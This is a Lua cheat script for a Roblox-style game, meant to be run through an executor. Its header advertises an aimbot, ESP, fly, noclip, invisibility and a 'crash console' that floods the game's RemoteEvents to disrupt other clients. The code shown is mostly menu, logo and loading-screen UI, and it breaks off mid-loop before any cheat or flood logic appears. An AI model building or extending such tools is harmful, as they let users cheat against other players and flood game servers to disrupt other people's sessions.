--[[
    se33da cheats v3 - "orbital" space UI
    Phone + PC · loading screen · logo · aimbot auto-track · auto shot
    free camera · crash console (remote flood) · ESP · fly · invisible ...

    Executor usage: paste into an executor and run inside a game.
    PC: drag title bar, RightShift hides/shows. Freecam: WASD + Space/Ctrl,
    Shift = boost. Phone: on-screen pads and drag to look.

    Client-side only. Server-validated anti-cheats can reject movement.
    Crash console floods the game's RemoteEvents - how hard it hits other
    clients depends on the game's own replication. Invisible is local-only.
--]]

local ENV = (getgenv and getgenv()) or _G
if ENV.se33da and ENV.se33da.destroy then
    pcall(ENV.se33da.destroy)
end

local BUILD_ID = "se33da/v3/" .. tostring(os.time()) .. "/" .. tostring(math.random(100000, 999999))

local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local Lighting = game:GetService("Lighting")
local TweenService = game:GetService("TweenService")
local VirtualUser = game:GetService("VirtualUser")
local TeleportService = game:GetService("TeleportService")

local LocalPlayer = Players.LocalPlayer
repeat task.wait() until LocalPlayer

local st = {
    speed = { on = false, value = 16, orig = 16 },
    jump = { on = false, value = 50, origPower = 50, origUse = true },
    infJump = false,
    fly = false,
    vertical = 0,
    noclip = false,
    noclipParts = setmetatable({}, { __mode = "k" }),
    invisible = false,
    invisibleParts = setmetatable({}, { __mode = "k" }),
    invisibleGui = setmetatable({}, { __mode = "k" }),
    esp = false,
    espTeam = false,
    fullbright = false,
    antiafk = false,
    aim = { on = false, autofire = false, team = false, fov = 240, smooth = 65, nextShot = 0 },
    norecoil = false,
    freecam = {
        on = false, cf = nil, yaw = 0, pitch = 0,
        fwd = false, back = false, left = false, right = false,
        up = false, down = false, fast = false, savedSpeed = nil,
    },
    crash = { busy = false, rate = 5, duration = 4, label = nil },
}

local conns = {}
local function track(conn)
    table.insert(conns, conn)
    return conn
end

local function getChar()
    return LocalPlayer.Character
end

local function getHumanoid()
    local char = getChar()
    return char and char:FindFirstChildOfClass("Humanoid") or nil
end

local function getHRP()
    local char = getChar()
    return char and char:FindFirstChild("HumanoidRootPart") or nil
end

local function getHead(plr)
    local char = plr.Character
    if not char then return nil end
    return char:FindFirstChild("Head") or char:FindFirstChild("HumanoidRootPart")
end

local function isAlive(plr)
    local char = plr.Character
    local hum = char and char:FindFirstChildOfClass("Humanoid")
    return hum ~= nil and hum.Health > 0 and char:FindFirstChild("HumanoidRootPart") ~= nil
end

-- orbital palette ------------------------------------------------------------
local PAL = {
    bg0 = Color3.fromRGB(4, 5, 14),
    bg1 = Color3.fromRGB(13, 12, 32),
    panel = Color3.fromRGB(18, 20, 42),
    panel2 = Color3.fromRGB(27, 30, 60),
    panel3 = Color3.fromRGB(38, 42, 82),
    stroke = Color3.fromRGB(66, 74, 128),
    text = Color3.fromRGB(236, 239, 255),
    sub = Color3.fromRGB(152, 160, 200),
    accent = Color3.fromRGB(0, 229, 255),
    violet = Color3.fromRGB(160, 96, 255),
    pink = Color3.fromRGB(255, 86, 214),
    danger = Color3.fromRGB(255, 72, 104),
    dark = Color3.fromRGB(4, 6, 12),
}

local make
do
    local function new(class, props, parent)
        local inst = Instance.new(class)
        for k, v in pairs(props or {}) do
            inst[k] = v
        end
        if parent then inst.Parent = parent end
        return inst
    end
    make = new
end

local function tween(obj, time, props, style, delay)
    local info = TweenInfo.new(
        time or 0.2,
        style or Enum.EasingStyle.Quad,
        Enum.EasingDirection.Out,
        0,
        false,
        delay or 0
    )
    local t = TweenService:Create(obj, info, props)
    t:Play()
    return t
end

local function lookAtSafe(from, to)
    local dir = to - from
    local up = Vector3.new(0, 1, 0)
    if dir.Magnitude > 1e-4 and math.abs(dir.Unit.Y) > 0.995 then
        up = Vector3.new(0, 0, -1)
    end
    return CFrame.lookAt(from, to, up)
end

local destroy -- assigned at the end of the build

-- gui shell -----------------------------------------------------------------
local guiParent
do
    local hui
    pcall(function() hui = gethui() end)
    if hui then
        guiParent = hui
    else
        local cg
        pcall(function() cg = game:GetService("CoreGui") end)
        guiParent = cg
    end
    if not guiParent then
        guiParent = LocalPlayer:FindFirstChild("PlayerGui") or LocalPlayer:WaitForChild("PlayerGui")
    end
end

local screen = Instance.new("ScreenGui")
screen.Name = "se33da_cheats"
screen.ResetOnSpawn = false
screen.IgnoreGuiInset = true
screen.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
screen.DisplayOrder = 1000

local parented = pcall(function()
    screen.Parent = guiParent
end)
if not parented then
    screen.Parent = LocalPlayer:WaitForChild("PlayerGui")
end

local function addCorner(inst, radius)
    local c = Instance.new("UICorner")
    c.CornerRadius = radius
    c.Parent = inst
    return c
end

local function addStroke(inst, color, thickness, transparency)
    local s = Instance.new("UIStroke")
    s.Color = color
    s.Thickness = thickness or 1
    s.Transparency = transparency or 0
    s.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
    s.Parent = inst
    return s
end

local function addGradient(inst, c1, c2, rotation)
    local g = Instance.new("UIGradient")
    g.Color = ColorSequence.new(c1, c2)
    g.Rotation = rotation or 0
    g.Parent = inst
    return g
end

-- starfield ----------------------------------------------------------------
local function starfield(parent, count, zindex)
    local holder = make("Frame", {
        Name = "stars",
        Size = UDim2.fromScale(1, 1),
        BackgroundTransparency = 1,
        ZIndex = zindex or 1,
        ClipsDescendants = true,
    }, parent)

    for _ = 1, count do
        local size = math.random(1, 3)
        local starColor = math.random() < 0.82 and Color3.new(1, 1, 1)
            or (math.random() < 0.5 and PAL.accent or PAL.violet)
        local star = make("Frame", {
            Position = UDim2.fromScale(math.random(), math.random()),
            Size = UDim2.fromOffset(size, size),
            BackgroundColor3 = starColor,
            BackgroundTransparency = math.random(30, 85) / 100,
            BorderSizePixel = 0,
            ZIndex = zindex or 1,
        }, holder)
        addCorner(star, UDim.new(1, 0))
        local twinkle = TweenService:Create(
            star,
            TweenInfo.new(math.random(8, 26) / 10, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut, -1, true),
            { BackgroundTransparency = math.random(70, 95) / 100 }
        )
        twinkle:Play()
    end
    return holder
end

-- logo ----------------------------------------------------------------------
local function buildLogo(parent, size, showWord)
    local width = showWord and math.floor(size * 5.6) or size
    local holder = make("Frame", {
        Name = "logo",
        Size = UDim2.fromOffset(width, size),
        BackgroundTransparency = 1,
    }, parent)

    local ring = make("Frame", {
        Size = UDim2.fromOffset(size, size),
        BackgroundTransparency = 1,
    }, holder)
    addCorner(ring, UDim.new(1, 0))
    local ringStroke = addStroke(ring, PAL.accent, math.max(1.5, size / 20))
    local ringGrad = Instance.new("UIGradient")
    ringGrad.Color = ColorSequence.new({
        ColorSequenceKeypoint.new(0, PAL.accent),
        ColorSequenceKeypoint.new(0.5, PAL.violet),
        ColorSequenceKeypoint.new(1, PAL.pink),
    })
    ringGrad.Rotation = 40
    ringGrad.Parent = ringStroke

    local core = make("Frame", {
        AnchorPoint = Vector2.new(0.5, 0.5),
        Position = UDim2.fromScale(0.5, 0.5),
        Size = UDim2.fromScale(0.7, 0.7),
        BackgroundColor3 = PAL.bg1,
        BorderSizePixel = 0,
    }, holder)
    addCorner(core, UDim.new(1, 0))
    local coreGrad = addGradient(core, PAL.panel, PAL.bg0, 120)
    local coreStroke = addStroke(core, PAL.violet, 1, 0.35)

    local letter = make("TextLabel", {
        Position = UDim2.fromOffset(0, 0),
        Size = UDim2.fromScale(1, 1),
        BackgroundTransparency = 1,
        Font = Enum.Font.GothamBlack,
        Text = "S",
        TextSize = math.floor(size * 0.44),
        TextColor3 = Color3.new(1, 1, 1),
    }, core)
    local letterGrad = Instance.new("UIGradient")
    letterGrad.Color = ColorSequence.new(PAL.accent, PAL.pink)
    letterGrad.Rotation = 90
    letterGrad.Parent = letter

    local dot = make("Frame", {
        AnchorPoint = Vector2.new(0.5, 0.5),
        Position = UDim2.new(0.82, 0, 0.2, 0),
        Size = UDim2.fromOffset(math.max(3, math.floor(size * 0.13)), math.max(3, math.floor(size * 0.13))),
        BackgroundColor3 = PAL.pink,
        BorderSizePixel = 0,
    }, holder)
    addCorner(dot, UDim.new(1, 0))

    local dot2 = make("Frame", {
        AnchorPoint = Vector2.new(0.5, 0.5),
        Position = UDim2.new(0.2, 0, 0.8, 0),
        Size = UDim2.fromOffset(math.max(2, math.floor(size * 0.09)), math.max(2, math.floor(size * 0.09))),
        BackgroundColor3 = PAL.accent,
        BorderSizePixel = 0,
    }, holder)
    addCorner(dot2, UDim.new(1, 0))

    if showWord then
        local word = make("TextLabel", {
            Position = UDim2.new(0, size + math.floor(size * 0.3), 0, -math.floor(size * 0.08)),
            Size = UDim2.new(1, -size - math.floor(size * 0.3), 0, math.floor(size * 0.66)),
            BackgroundTransparency = 1,
            Font = Enum.Font.GothamBlack,
            Text = "se33da",
            TextSize = math.floor(size * 0.58),
            TextColor3 = Color3.new(1, 1, 1),
            TextXAlignment = Enum.TextXAlignment.Left,
        }, holder)
        local wordGrad = Instance.new("UIGradient")
        wordGrad.Color = ColorSequence.new(PAL.text, PAL.accent)
        wordGrad.Parent = word

        make("TextLabel", {
            Position = UDim2.new(0, size + math.floor(size * 0.36), 0, math.floor(size * 0.58)),
            Size = UDim2.new(1, -size, 0, math.floor(size * 0.3)),
            BackgroundTransparency = 1,
            Font = Enum.Font.GothamBold,
            Text = "C H E A T S",
            TextSize = math.floor(size * 0.21),
            TextColor3 = PAL.sub,
            TextXAlignment = Enum.TextXAlignment.Left,
        }, holder)
    end

    return holder
end

-- window --------------------------------------------------------------------
local root = make("Frame", {
    Name = "main",
    AnchorPoint = Vector2.new(0.5, 0.5),
    Position = UDim2.fromScale(0.5, 0.5),
    Size = UDim2.fromOffset(330, 486),
    BackgroundColor3 = PAL.bg1,
    BorderSizePixel = 0,
}, screen)
addCorner(root, UDim.new(0, 14))
addGradient(root, PAL.bg1, PAL.bg0, 115)
local rootStroke = addStroke(root, PAL.stroke, 1, 0.5)
local rootGlow = addStroke(root, PAL.violet, 3, 0.93)

-- faint stars behind the window content
starfield(root, 26, 0)

local uiScale = Instance.new("UIScale")
uiScale.Parent = root

local function updateScale()
    local cam = workspace.CurrentCamera
    local vp = cam and cam.ViewportSize or Vector2.new(1280, 720)
    uiScale.Scale = math.clamp(math.min(vp.X / 400, vp.Y / 760), 0.6, 1.15)
end
updateScale()

local function watchCamera(cam)
    if cam then
        track(cam:GetPropertyChangedSignal("ViewportSize"):Connect(updateScale))
    end
end
watchCamera(workspace.CurrentCamera)
track(workspace:GetPropertyChangedSignal("CurrentCamera"):Connect(function()
    watchCamera(workspace.CurrentCamera)
    updateScale()
end))

local function makeDraggable(handle, frame)
    local dragging = false
    local dragStart, startPos
    handle.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1
            or input.UserInputType == Enum.UserInputType.Touch
        then
            dragging = true
            dragStart = input.Position
            startPos = frame.Position
        end
    end)
    track(UserInputService.InputChanged:Connect(function(input)
        if not dragging then return end
        if input.UserInputType ~= Enum.UserInputType.MouseMovement
            and input.UserInputType ~= Enum.UserInputType.Touch
        then
            return
        end
        local delta = input.Position - dragStart
        frame.Position = UDim2.new(
            startPos.X.Scale,
            startPos.X.Offset + delta.X,
            startPos.Y.Scale,
            startPos.Y.Offset + delta.Y
        )
    end))
    track(UserInputService.InputEnded:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1
            or input.UserInputType == Enum.UserInputType.Touch
        then
            dragging = false
        end
    end))
end

local titleBar = make("Frame", {
    Name = "titleBar",
    Size = UDim2.new(1, 0, 0, 60),
    BackgroundTransparency = 1,
    Active = true,
}, root)
makeDraggable(titleBar, root)

local headerLogo = buildLogo(titleBar, 26, true)
headerLogo.AnchorPoint = Vector2.new(0, 0.5)
headerLogo.Position = UDim2.new(0, 14, 0.5, 0)

local minBtn = make("TextButton", {
    Name = "minimize",
    AnchorPoint = Vector2.new(1, 0.5),
    Position = UDim2.new(1, -12, 0.5, 0),
    Size = UDim2.fromOffset(30, 28),
    BackgroundColor3 = PAL.panel2,
    Text = "-",
    Font = Enum.Font.GothamBold,
    TextSize = 20,
    TextColor3 = PAL.sub,
    AutoButtonColor = false,
    BorderSizePixel = 0,
}, titleBar)
addCorner(minBtn, UDim.new(0, 7))
addStroke(minBtn, PAL.stroke, 1, 0.4)

local tabBar = make("Frame", {
    Position = UDim2.new(0, 10, 0, 60),
    Size = UDim2.new(1, -20, 0, 30),
    BackgroundTransparency = 1,
}, root)
make("UIListLayout", {
    FillDirection = Enum.FillDirection.Horizontal,
    Padding = UDim.new(0, 4),
    SortOrder = Enum.SortOrder.LayoutOrder,
}, tabBar)

local content = make("Frame", {
    Position = UDim2.new(0, 0, 0, 98),
    Size = UDim2.new(1, 0, 1, -134),
    BackgroundTransparency = 1,
}, root)

local footer = make("Frame", {
    Position = UDim2.new(0, 10, 1, -34),
    Size = UDim2.new(1, -20, 0, 24),
    BackgroundTransparency = 1,
}, root)
local footerDot = make("Frame", {
    AnchorPoint = Vector2.new(0, 0.5),
    Position = UDim2.new(0, 0, 0.5, 0),
    Size = UDim2.fromOffset(6, 6),
    BackgroundColor3 = PAL.accent,
    BorderSizePixel = 0,
}, footer)
addCorner(footerDot, UDim.new(1, 0))
local footerLabel = make("TextLabel", {
    Position = UDim2.new(0, 12, 0, 0),
    Size = UDim2.new(1, -12, 1, 0),
    BackgroundTransparency = 1,
    Font = Enum.Font.GothamMedium,
    Text = "se33da v3 · orbital",
    TextSize = 10,
    TextColor3 = PAL.sub,
    TextXAlignment = Enum.TextXAlignment.Left,
}, footer)

-- components ----------------------------------------------------------------
local function sectionLabel(parent, text)
    local holder = make("Frame", {
        Size = UDim2.new(1, 0, 0, 22),
        BackgroundTransparency = 1,
    }, parent)
    make("TextLabel", {
        Size = UDim2.new(0, 200, 1, 0),
        BackgroundTransparency = 1,
        Font = Enum.Font.GothamBold,
        Text = string.upper(text),
        TextSize = 10,
        TextColor3 = PAL.violet,
        TextXAlignment = Enum.TextXAlignment.Left,
    }, holder)
    make("Frame", {
        AnchorPoint = Vector2.new(0, 0.5),
        Position = UDim2.new(0, 110, 0.5, 0),
        Size = UDim2.new(1, -110, 0, 1),
        BackgroundColor3 = PAL.stroke,
        BackgroundTransparency = 0.55,
        BorderSizePixel = 0,
    }, holder)
    return holder
end

local function createToggle(parent, labelText, default, callback)
    local row = make("TextButton", {
        Size = UDim2.new(1, 0, 0, 42),
        BackgroundColor3 = PAL.panel,
        Text = "",
        AutoButtonColor = false,
        BorderSizePixel = 0,
    }, parent)
    addCorner(row, UDim.new(0, 9))
    addStroke(row, PAL.stroke, 1, 0.55)
    make("TextLabel", {
        Position = UDim2.new(0, 12, 0, 0),
        Size = UDim2.new(1, -76, 1, 0),
        BackgroundTransparency = 1,
        Font = Enum.Font.GothamMedium,
        Text = labelText,
        TextSize = 13,
        TextColor3 = PAL.text,
        TextXAlignment = Enum.TextXAlignment.Left,
    }, row)

    local pill = make("Frame", {
        AnchorPoint = Vector2.new(1, 0.5),
        Position = UDim2.new(1, -12, 0.5, 0),
        Size = UDim2.fromOffset(42, 22),
        BackgroundColor3 = PAL.panel3,
        BorderSizePixel = 0,
    }, row)
    addCorner(pill, UDim.new(1, 0))
    local pillStroke = addStroke(pill, PAL.stroke, 1, 0.4)
    local knob = make("Frame", {
        AnchorPoint = Vector2.new(0, 0.5),
        Position = UDim2.new(0, 2, 0.5, 0),
        Size = UDim2.fromOffset(18, 18),
        BackgroundColor3 = PAL.sub,
        BorderSizePixel = 0,
    }, pill)
    addCorner(knob, UDim.new(1, 0))

    local value = false
    local function set(on, fire)
        value = on and true or false
        if value then
            pill.BackgroundColor3 = PAL.accent
            pillStroke.Transparency = 1
            knob.BackgroundColor3 = PAL.dark
            tween(knob, 0.16, { Position = UDim2.new(1, -20, 0.5, 0) }, Enum.EasingStyle.Quad)
            tween(pill, 0.16, { BackgroundColor3 = PAL.accent })
        else
            pill.BackgroundColor3 = PAL.panel3
            pillStroke.Transparency = 0.4
            knob.BackgroundColor3 = PAL.sub
            tween(knob, 0.16, { Position = UDim2.new(0, 2, 0.5, 0) }, Enum.EasingStyle.Quad)
        end
        if fire and callback then
            local ok, err = pcall(callback, value)
            if not ok then
                warn("[se33da] toggle '" .. labelText .. "': " .. tostring(err))
            end
        end
    end
    row.Activated:Connect(function()
        set(not value, true)
    end)
    set(default, false)
    return set
end

local function createSlider(parent, labelText, min, max, default, callback)
    local row = make("Frame", {
        Size = UDim2.new(1, 0, 0, 48),
        BackgroundColor3 = PAL.panel,
        BorderSizePixel = 0,
    }, parent)
    addCorner(row, UDim.new(0, 9))
    addStroke(row, PAL.stroke, 1, 0.55)
    make("TextLabel", {
        Position = UDim2.new(0, 12, 0, 5),
        Size = UDim2.new(1, -70, 0, 16),
        BackgroundTransparency = 1,
        Font = Enum.Font.GothamMedium,
        Text = labelText,
        TextSize = 12,
        TextColor3 = PAL.sub,
        TextXAlignment = Enum.TextXAlignment.Left,
    }, row)
    local valueLabel = make("TextLabel", {
        Position = UDim2.new(1, -62, 0, 5),
        Size = UDim2.new(0, 50, 0, 16),
        BackgroundTransparency = 1,
        Font = Enum.Font.GothamBold,
        Text = tostring(default),
        TextSize = 12,
        TextColor3 = PAL.accent,
        TextXAlignment = Enum.TextXAlignment.Right,
    }, row)

    local trackFrame = make("Frame", {
        Position = UDim2.new(0, 12, 0, 31),
        Size = UDim2.new(1, -24, 0, 7),
        BackgroundColor3 = PAL.panel3,
        BorderSizePixel = 0,
    }, row)
    addCorner(trackFrame, UDim.new(1, 0))
    local fill = make("Frame", {
        Size = UDim2.new(0, 0, 1, 0),
        BackgroundColor3 = PAL.accent,
        BorderSizePixel = 0,
    }, trackFrame)
    addCorner(fill, UDim.new(1, 0))
    addGradient(fill, PAL.accent, PAL.violet)
    local knob = make("Frame", {
        AnchorPoint = Vector2.new(0.5, 0.5),
        Position = UDim2.new(0, 0, 0.5, 0),
        Size = UDim2.fromOffset(16, 16),
        BackgroundColor3 = PAL.text,
        BorderSizePixel = 0,
        ZIndex = 2,
    }, trackFrame)
    addCorner(knob, UDim.new(1, 0))
    addStroke(knob, PAL.accent, 1.5, 0.2)

    local value = default
    local function paint(v)
        value = math.floor(math.clamp(v, min, max) + 0.5)
        local pct = (value - min) / math.max(1, max - min)
        fill.Size = UDim2.new(pct, 0, 1, 0)
        knob.Position = UDim2.new(pct, 0, 0.5, 0)
        valueLabel.Text = tostring(value)
        if callback then
            local ok, err = pcall(callback, value)
            if not ok then
                warn("[se33da] slider '" .. labelText .. "': " .. tostring(err))
            end
        end
    end
    local function fromX(x)
        local ax = trackFrame.AbsolutePosition.X
        local aw = trackFrame.AbsoluteSize.X
        if aw <= 0 then return end
        paint(min + (max - min) * math.clamp((x - ax) / aw, 0, 1))
    end

    local hit = make("TextButton", {
        Position = UDim2.new(0, -4, 0, 18),
        Size = UDim2.new(1, 8, 0, 30),
        BackgroundTransparency = 1,
        Text = "",
        ZIndex = 5,
    }, row)
    local dragging = false
    hit.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.Touch
            or input.UserInputType == Enum.UserInputType.MouseButton1
        then
            dragging = true
            fromX(input.Position.X)
        end
    end)
    track(UserInputService.InputChanged:Connect(function(input)
        if not dragging then return end
        if input.UserInputType == Enum.UserInputType.Touch
            or input.UserInputType == Enum.UserInputType.MouseMovement
        then
            fromX(input.Position.X)
        end
    end))
    track(UserInputService.InputEnded:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.Touch
            or input.UserInputType == Enum.UserInputType.MouseButton1
        then
            dragging = false
        end
    end))

    paint(default)
    return paint
end

local function createButton(parent, labelText, color, callback)
    local btn = make("TextButton", {
        Size = UDim2.new(1, 0, 0, 40),
        BackgroundColor3 = color or PAL.panel,
        Text = labelText,
        Font = Enum.Font.GothamBold,
        TextSize = 13,
        TextColor3 = PAL.text,
        AutoButtonColor = false,
        BorderSizePixel = 0,
    }, parent)
    addCorner(btn, UDim.new(0, 9))
    addStroke(btn, PAL.stroke, 1, 0.55)
    btn.Activated:Connect(function()
        local ok, err = pcall(callback)
        if not ok then
            warn("[se33da] button '" .. labelText .. "': " .. tostring(err))
        end
    end)
    return btn
end

local function bindHold(btn, onDown, onUp)
    local active = nil
    btn.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.Touch
            or input.UserInputType == Enum.UserInputType.MouseButton1
        then
            active = input
            onDown()
        end
    end)
    btn.InputEnded:Connect(function(input)
        if input == active then
            active = nil
            onUp()
        end
    end)
    track(UserInputService.InputEnded:Connect(function(input)
        if input == active then
            active = nil
            onUp()
        end
    end))
end

-- tabs ----------------------------------------------------------------------
local tabPages = {}
local tabHooks = {}
local selectTab

local function createTab(name, index)
    local btn = make("TextButton", {
        Size = UDim2.new(1 / 6, -4, 1, 0),
        LayoutOrder = index,
        BackgroundColor3 = PAL.panel,
        Text = name,
        Font = Enum.Font.GothamBold,
        TextSize = 9,
        TextColor3 = PAL.sub,
        AutoButtonColor = false,
        BorderSizePixel = 0,
    }, tabBar)
    addCorner(btn, UDim.new(0, 6))

    local page = make("ScrollingFrame", {
        Name = name,
        Size = UDim2.fromScale(1, 1),
        BackgroundTransparency = 1,
        Visible = false,
        BorderSizePixel = 0,
        ScrollBarThickness = 3,
        ScrollBarImageColor3 = PAL.stroke,
        ScrollingDirection = Enum.ScrollingDirection.Y,
        AutomaticCanvasSize = Enum.AutomaticSize.Y,
        CanvasSize = UDim2.new(0, 0, 0, 0),
    }, content)
    make("UIPadding", {
        PaddingTop = UDim.new(0, 8),
        PaddingBottom = UDim.new(0, 8),
        PaddingLeft = UDim.new(0, 10),
        PaddingRight = UDim.new(0, 10),
    }, page)
    make("UIListLayout", {
        Padding = UDim.new(0, 6),
        SortOrder = Enum.SortOrder.LayoutOrder,
    }, page)

    local entry = { btn = btn, page = page, name = name }
    table.insert(tabPages, index, entry)
    btn.Activated:Connect(function()
        if selectTab then selectTab(index) end
    end)
    return page
end

selectTab = function(index)
    for i, entry in ipairs(tabPages) do
        local active = i == index
        entry.page.Visible = active
        entry.btn.BackgroundColor3 = active and PAL.panel2 or PAL.panel
        entry.btn.TextColor3 = active and PAL.accent or PAL.sub
    end
    local hook = tabHooks[index]
    if hook then
        pcall(hook)
    end
end

-- floating orb / minimize ----------------------------------------------------
local fab = make("TextButton", {
    Name = "fab",
    AnchorPoint = Vector2.new(0.5, 0.5),
    Position = UDim2.new(1, -58, 0.42, 0),
    Size = UDim2.fromOffset(54, 54),
    BackgroundColor3 = PAL.bg1,
    Text = "S",
    Font = Enum.Font.GothamBlack,
    TextSize = 20,
    TextColor3 = PAL.accent,
    AutoButtonColor = false,
    BorderSizePixel = 0,
    Visible = false,
}, screen)
addCorner(fab, UDim.new(1, 0))
addGradient(fab, PAL.panel2, PAL.bg0, 135)
local fabStroke = addStroke(fab, PAL.accent, 1.5, 0.15)
local fabRing = make("Frame", {
    AnchorPoint = Vector2.new(0.5, 0.5),
    Position = UDim2.fromScale(0.5, 0.5),
    Size = UDim2.fromScale(1, 1),
    BackgroundTransparency = 1,
}, fab)
addCorner(fabRing, UDim.new(1, 0))
local fabRingStroke = addStroke(fabRing, PAL.violet, 1, 0.6)
local fabDot = make("Frame", {
    AnchorPoint = Vector2.new(0.5, 0.5),
    Position = UDim2.new(0.5, 0, 0, 0),
    Size = UDim2.fromOffset(5, 5),
    BackgroundColor3 = PAL.pink,
    BorderSizePixel = 0,
}, fabRing)
addCorner(fabDot, UDim.new(1, 0))

local function setMinimized(on)
    root.Visible = not on
    fab.Visible = on
end
minBtn.Activated:Connect(function() setMinimized(true) end)
fab.Activated:Connect(function() setMinimized(false) end)

-- toast ---------------------------------------------------------------------
local activeToasts = 0
local function notify(text, color)
    activeToasts += 1
    local slot = activeToasts
    local toast = make("TextLabel", {
        Name = "toast",
        AnchorPoint = Vector2.new(0.5, 0.5),
        Position = UDim2.new(0.5, 0, 0, 70 + (slot - 1) * 40),
        Size = UDim2.fromOffset(240, 32),
        BackgroundColor3 = PAL.bg1,
        BackgroundTransparency = 0.06,
        Text = text,
        Font = Enum.Font.GothamBold,
        TextSize = 12,
        TextColor3 = color or PAL.accent,
        BorderSizePixel = 0,
        ZIndex = 30,
    }, screen)
    addCorner(toast, UDim.new(1, 0))
    addStroke(toast, color or PAL.accent, 1, 0.5)
    tween(toast, 0.5, { BackgroundTransparency = 1, TextTransparency = 1 }, Enum.EasingStyle.Quad, 1.6)
    task.delay(2.4, function()
        if toast and toast.Parent then
            toast:Destroy()
        end
        activeToasts -= 1
    end)
end

-- hide / show with RightShift -------------------------------------------------
track(UserInputService.InputBegan:Connect(function(input, gameProcessed)
    if gameProcessed then return end
    if input.KeyCode == Enum.KeyCode.RightShift then
        if root.Visible then
            setMinimized(true)
        else
            setMinimized(false)
        end
    end
end))

-- loading screen -------------------------------------------------------------
root.Visible = false

local loading = make("Frame", {
    Name = "loading",
    Size = UDim2.fromScale(1, 1),
    BackgroundColor3 = PAL.bg0,
    BorderSizePixel = 0,
    ZIndex = 50,
    Active = true,
}, screen)
addGradient(loading, PAL.bg1, PAL.bg0, 100)

starfield(loading, 90, 1)

local loadMount = make("Frame", {
    AnchorPoint = Vector2.new(0.5, 0.5),
    Position = UDim2.new(0.5, 0, 0.44, 0),
    Size = UDim2.fromOffset(300, 210),
    BackgroundTransparency = 1,
    ZIndex = 2,
}, loading)

local loadEmblem = buildLogo(loadMount, 64, false)
loadEmblem.AnchorPoint = Vector2.new(0.5, 0)
loadEmblem.Position = UDim2.new(0.5, 0, 0, 0)

local orbit = make("Frame", {
    AnchorPoint = Vector2.new(0.5, 0.5),
    Position = UDim2.new(0.5, 0, 0, 32),
    Size = UDim2.fromOffset(96, 96),
    BackgroundTransparency = 1,
    ZIndex = 2,
}, loadMount)
local orbitDot = make("Frame", {
    AnchorPoint = Vector2.new(0.5, 0.5),
    Position = UDim2.new(0.5, 0, 0, 0),
    Size = UDim2.fromOffset(5, 5),
    BackgroundColor3 = PAL.accent,
    BorderSizePixel = 0,
}, orbit)
addCorner(orbitDot, UDim.new(1, 0))
TweenService:Create(orbit, TweenInfo.new(4, Enum.EasingStyle.Linear, Enum.EasingDirection.InOut, -1), { Rotation = 360 }):Play()

local loadWord = make("TextLabel", {
    Position = UDim2.new(0, 0, 0, 84),
    Size = UDim2.new(1, 0, 0, 44),
    BackgroundTransparency = 1,
    Font = Enum.Font.GothamBlack,
    Text = "se33da",
    TextSize = 40,
    TextColor3 = Color3.new(1, 1, 1),
    ZIndex = 2,
}, loadMount)
local loadWordGrad = Instance.new("UIGradient")
loadWordGrad.Color = ColorSequence.new({
    ColorSequenceKeypoint.new(0, PAL.text),
    ColorSequenceKeypoint.new(0.5, PAL.accent),
    ColorSequenceKeypoint.new(1, PAL.pink),
})
loadWordGrad.Rotation = 15
loadWordGrad.Parent = loadWord

make("TextLabel", {
    Position = UDim2.new(0, 0, 0, 126),
    Size = UDim2.new(1, 0, 0, 16),
    BackgroundTransparency = 1,
    Font = Enum.Font.GothamBold,
    Text = "C  H  E  A  T  S     ·     O  R  B  I  T  A  L",
    TextSize = 10,
    TextColor3 = PAL.sub,
    ZIndex = 2,
}, loadMount)

local loadTrack = make("Frame", {
    Position = UDim2.new(0, 40, 0, 160),
    Size = UDim2.new(1, -80, 0, 4),
    BackgroundColor3 = PAL.panel3,
    BorderSizePixel = 0,
    ZIndex = 2,
}, loadMount)
addCorner(loadTrack, UDim.new(1, 0))
local loadFill = make("Frame", {
    Size = UDim2.new(0, 0, 1, 0),
    BackgroundColor3 = PAL.accent,
    BorderSizePixel = 0,
    ZIndex = 2,
}, loadTrack)
addCorner(loadFill, UDim.new(1, 0))
addGradient(loadFill, PAL.accent, PAL.pink)

local loadPercent = make("TextLabel", {
    Position = UDim2.new(0, 0, 0, 170),
    Size = UDim2.new(1, 0, 0, 14),
    BackgroundTransparency = 1,
    Font = Enum.Font.GothamBold,
    Text = "0%",
    TextSize = 11,
    TextColor3 = PAL.accent,
    ZIndex = 2,
}, loadMount)

local loadLog = make("TextLabel", {
    Position = UDim2.new(0, 0, 0, 188),
    Size = UDim2.new(1, 0, 0, 14),
    BackgroundTransparency = 1,
    Font = Enum.Font.GothamMedium,
    Text = "initializing se33da kernel",
    TextSize = 10,
    TextColor3 = PAL.sub,
    ZIndex = 2,
}, loadMount)

local loadHint = make("TextLabel", {
    AnchorPoint = Vector2.new(0.5, 0.5),
    Position = UDim2.new(0.5, 0, 1, -28),
    Size = UDim2.fromOffset(180, 16),
    BackgroundTransparency = 1,
    Font = Enum.Font.GothamMedium,
    Text = "tap to skip",
    TextSize = 10,
    TextColor3 = PAL.sub,
    TextTransparency = 0.5,
    ZIndex = 2,
}, loading)

local loadSkip = make("TextButton", {
    Size = UDim2.fromScale(1, 1),
    BackgroundTransparency = 1,
    Text = "",
    ZIndex = 3,
}, loading)

local loadingFinished = false
local function finishLoading()
    if loadingFinished then return end
    loadingFinished = true
    root.Visible = true
    for _, d in ipairs(loading:GetDescendants()) do
        if d:IsA("TextLabel") or d:IsA("TextButton") then
            tween(d, 0.35, { TextTransparency = 1 })
        end
        if d:IsA("Frame") then
            tween(d, 0.35, { BackgroundTransparency = 1 })
        end
        if d:IsA("UIStroke") then
            tween(d, 0.35, { Transparency = 1 })
        end
    end
    tween(loading, 0.35, { BackgroundTransparency = 1 })
    task.delay(0.4, function()
        if loading and loading.Parent then
            loading:Destroy()
        end
    end)
end
loadSkip.Activated:Connect(finishLoading)

task.spawn(function()
    local bootLines = {
        { 0.00, "initializing se33da kernel" },
        { 0.22, "linking mobile + desktop input" },
        { 0.42, "calibrating aim assist" },
        { 0.62, "mounting orbital interface" },
        { 0.82, "orbital uplink established" },
    }
    local t0 = os.clock()
    local duration = 2.2
    while not loadingFinished do
